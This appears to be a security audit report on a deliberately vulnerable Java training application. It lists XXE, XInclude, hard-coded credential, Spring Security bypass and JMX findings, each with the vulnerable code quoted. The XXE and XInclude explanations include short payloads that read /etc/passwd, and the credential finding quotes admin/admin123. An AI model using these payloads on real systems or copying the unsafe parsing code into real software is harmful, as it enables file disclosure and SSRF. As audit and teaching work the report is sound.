### [CRITICAL] XXE file disclosure via unsafe DocumentBuilder parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
              DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              DocumentBuilder db = dbf.newDocumentBuilder();
              InputSource is = new InputSource(request.getInputStream());
              Document document = db.parse(is);  // parse xml

              // 遍历xml节点name和value
              StringBuilder buf = new StringBuilder();
              NodeList rootNodeList = document.getChildNodes();
              for (int i = 0; i < rootNodeList.getLength(); i++) {
                  Node rootNode = rootNodeList.item(i);
                  NodeList child = rootNode.getChildNodes();
                  for (int j = 0; j < child.getLength(); j++) {
                      Node node = child.item(j);
                      buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
                  }
              }
              return buf.toString();
```
- **Explanation**: The endpoint parses attacker-controlled XML with a default DocumentBuilder and returns node text content in the HTTP response. An attacker can define an external entity pointing to a local file or internal URL, for example `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, and the resolved entity content can be returned in the response, enabling direct file disclosure and SSRF.

### [HIGH] XInclude-based file disclosure/SSRF via unsafe DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
              DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              dbf.setXIncludeAware(true);   // 支持XInclude
              dbf.setNamespaceAware(true);  // 支持XInclude
              DocumentBuilder db = dbf.newDocumentBuilder();
              StringReader sr = new StringReader(body);
              InputSource is = new InputSource(sr);
              Document document = db.parse(is);  // parse xml

              NodeList rootNodeList = document.getChildNodes();
              response(rootNodeList);
```
- **Explanation**: The endpoint enables XInclude processing while parsing attacker-controlled XML and does not restrict XInclude resource resolution. An attacker can use elements such as `<xi:include href="file:///etc/passwd"/>` or an internal HTTP URL to cause local file inclusion, SSRF, or data leakage through processed document content.

### [HIGH] XXE via unsafe SAXParser XMLReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
              SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser saxParser = spf.newSAXParser();
              XMLReader xmlReader = saxParser.getXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The endpoint obtains an XMLReader from a default SAXParser and parses attacker-controlled XML without disabling DOCTYPE or external entity resolution. A malicious XML payload can trigger external entity processing, resulting in SSRF, local file access, or entity-expansion DoS.

### [HIGH] XXE via unsafe DocumentHelper parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled XML using dom4j `DocumentHelper.parseText` without hardening the underlying parser. In affected dom4j versions, this enables external entity processing, allowing an attacker to perform XXE attacks such as local file disclosure, SSRF, or entity-expansion DoS.

### [CRITICAL] XXE via unsafe XMLBeam ProjectedPayload
- **File**: `src/main/java/org/joychou/controller/XXE.java:435`
- **CWE**: CWE-611
- **Evidence**:
```
            @XBRead("//userName")
            String getUserName();
```
- **Explanation**: The `/xmlbeam/vuln` endpoint uses Spring `@ProjectedPayload` with XMLBeam `@XBRead` to evaluate an XPath expression against attacker-supplied XML. In affected XMLBeam versions, this can parse XML with external entities enabled, allowing XXE attacks such as local file disclosure, SSRF, or data exfiltration through the projected value.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### [HIGH] XML External Entity Injection in OOXML Parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint passes an attacker-controlled uploaded OOXML file directly to Apache POI’s `XSSFWorkbook` parser. With vulnerable POI-OOXML versions, the embedded XML parts can contain malicious external entity definitions. An attacker can upload a crafted `.xlsx` file to resolve external entities, enabling local file disclosure, server-side request forgery, or denial of service through entity expansion.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### [HIGH] XML External Entity (XXE) via xlsx-streamer XML parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
        StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application accepts a user-uploaded XLSX file and parses it using `StreamingReader`. XLSX files are ZIP archives containing XML parts such as `xl/workbook.xml`. Vulnerable versions of `xlsx-streamer` process these XML parts without disabling external entity resolution. An attacker can upload a crafted XLSX file containing an external entity declaration, causing the server to resolve the entity. This can be exploited to read arbitrary local files, perform server-side request forgery (SSRF) against internal services, or cause resource exhaustion, depending on the vulnerable library version and environment.

## src/main/java/org/joychou/security/WebSecurityConfig.java



### [CRITICAL] Hard-coded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application hard-codes user accounts and passwords directly in source code, including an administrative account. If the source code, build artifact, repository, or configuration is disclosed, an attacker can authenticate directly as `admin` and gain privileged access. These passwords are also weak and cannot be rotated without code changes.

### [HIGH] Authorization bypass via vulnerable regexMatchers rule (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-285
- **Evidence**:
```
                .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: This uses `regexMatchers` to enforce a deny rule, which is the vulnerable pattern associated with CVE-2022-22978 in affected Spring Security versions. An attacker can craft a request whose raw path is not matched by the security regex, but which Spring MVC normalizes or routes to `/black_path`. The Spring Security filter then allows the request while the application still serves the denied endpoint, bypassing the authorization control and exposing protected functionality.

## src/main/resources/logback-online.xml



### [HIGH] Insecure Logback JMX configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: The Logback JMX configurator is enabled in what appears to be an online/production configuration. If the Java process’s JMX interface is reachable by an attacker, the exposed Logback MBean can be used to modify logging configuration at runtime. This can allow an attacker to disable logging, alter log levels, add appenders, cause denial of service, or in some configurations load malicious appender classes, leading to integrity and availability compromise and potentially remote code execution.
